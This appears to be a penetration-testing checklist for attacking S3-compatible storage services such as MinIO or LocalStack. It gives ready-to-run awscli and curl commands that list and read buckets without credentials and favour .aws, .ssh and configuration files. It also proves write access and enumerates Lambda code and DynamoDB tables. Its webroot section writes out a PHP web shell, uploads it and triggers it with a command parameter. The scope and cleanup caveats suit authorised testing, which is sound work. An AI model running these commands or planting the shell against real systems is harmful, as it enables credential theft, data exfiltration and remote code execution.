# S3-compatible services

## Find and name the endpoint
- [ ] A bucket hostname in page source, an endpoint_url in leaked code, or a local service such as MinIO or LocalStack
- [ ] <WebHost> is the API endpoint, including its port; the website that consumes the objects may be a different host
curl -sk "<Scheme>://<WebHost>/"
- [ ] S3 is only one possible API: enumerate the services this implementation actually exposes instead of assuming stock AWS
At the pwn-broker prompt: tool install awscli, or sudo apt install -y awscli.

## Anonymous reads
- [ ] No credentials sent with --no-sign-request; an AccessDenied or signature error is different from a missing endpoint
aws s3 ls --endpoint-url <Scheme>://<WebHost> --no-sign-request
aws s3 ls s3://THE-BUCKET --endpoint-url <Scheme>://<WebHost> --no-sign-request
aws s3api get-bucket-acl --bucket THE-BUCKET --endpoint-url <Scheme>://<WebHost> --no-sign-request
- [ ] Listing denied but object names known from source or application traffic: request a specific object
aws s3 cp s3://THE-BUCKET/THE-KEY THE-LOCAL-FILE --endpoint-url <Scheme>://<WebHost> --no-sign-request
curl -sk "<Scheme>://<WebHost>/THE-BUCKET/THE-KEY"
- [ ] Read recursively only when the bucket is in scope; home-directory backups, .aws, .ssh, configuration and application source first

## Authenticated enumeration
Use a separate profile for credentials recovered from the application, not my own AWS profile:
aws configure --profile THE-PROFILE
aws s3 ls --endpoint-url <Scheme>://<WebHost> --profile THE-PROFILE
aws s3 ls s3://THE-BUCKET --recursive --endpoint-url <Scheme>://<WebHost> --profile THE-PROFILE
aws s3api get-bucket-acl --bucket THE-BUCKET --endpoint-url <Scheme>://<WebHost> --profile THE-PROFILE
- [ ] Some emulators accept placeholder credentials while real services do not; record whether the identity was authenticated
- [ ] A bucket's list, read and write permissions are separate; FULL_CONTROL for the current identity is stronger evidence than a public-listing assumption

## Prove a write without changing the application
printf 'authorized-write-test\n' > THE-MARKER.txt
aws s3 cp THE-MARKER.txt s3://THE-BUCKET/THE-MARKER.txt --endpoint-url <Scheme>://<WebHost> --profile THE-PROFILE
aws s3 cp s3://THE-BUCKET/THE-MARKER.txt - --endpoint-url <Scheme>://<WebHost> --profile THE-PROFILE
- [ ] For anonymous access, use --no-sign-request instead of --profile THE-PROFILE on each line
- [ ] A new, uniquely named object only: no overwrite of an existing key and no bucket-policy change for a write proof

## A bucket that backs a webroot
- [ ] The object listing matches the site's files and the web server executes the uploaded language; a writable bucket alone is not code execution
printf '<?php echo shell_exec($_GET["cmd"]); ?>' > THE-SHELL.php
aws s3 cp THE-SHELL.php s3://THE-BUCKET/THE-SHELL.php --endpoint-url <Scheme>://<WebHost> --profile THE-PROFILE
curl -sk -G "<Scheme>://THE-WEBSITE/THE-SHELL.php" --data-urlencode "cmd=id"
- [ ] For anonymous writes, replace the profile with --no-sign-request
- [ ] THE-WEBSITE is the consuming web vhost, not necessarily <WebHost>; the object key becomes its URL path
- [ ] A cleanup job deletes the object: repeat the upload and request together, not an endless loop against unrelated paths
- [ ] On success, continue with :Pb shells; for other upload filters and cleanup, :Pb upload

## Other AWS-compatible APIs on the same endpoint
Lambda function metadata and source, when that service exists:
aws lambda list-functions --endpoint-url <Scheme>://<WebHost> --no-sign-request
aws lambda get-function --function-name THE-FUNCTION --endpoint-url <Scheme>://<WebHost> --no-sign-request
- [ ] get-function returns Code.Location: download that exact URL, unzip the function and inspect it for secrets, routes and trust decisions
DynamoDB tables and a targeted read:
aws dynamodb list-tables --endpoint-url <Scheme>://<WebHost> --no-sign-request
aws dynamodb scan --table-name THE-TABLE --endpoint-url <Scheme>://<WebHost> --no-sign-request
- [ ] Add --profile THE-PROFILE for authenticated endpoints; do not create functions, tables or records merely to prove read access

## Clean up
aws s3 rm s3://THE-BUCKET/THE-MARKER.txt --endpoint-url <Scheme>://<WebHost> --profile THE-PROFILE
aws s3 rm s3://THE-BUCKET/THE-SHELL.php --endpoint-url <Scheme>://<WebHost> --profile THE-PROFILE
- [ ] Use --no-sign-request if those were anonymous objects; verify the keys are gone
- [ ] Only my objects deleted: never remove the bucket, its policy, pre-existing objects or application data
- [ ] Downloaded credentials and source retained as evidence with access restricted; local shell files and marker copies removed
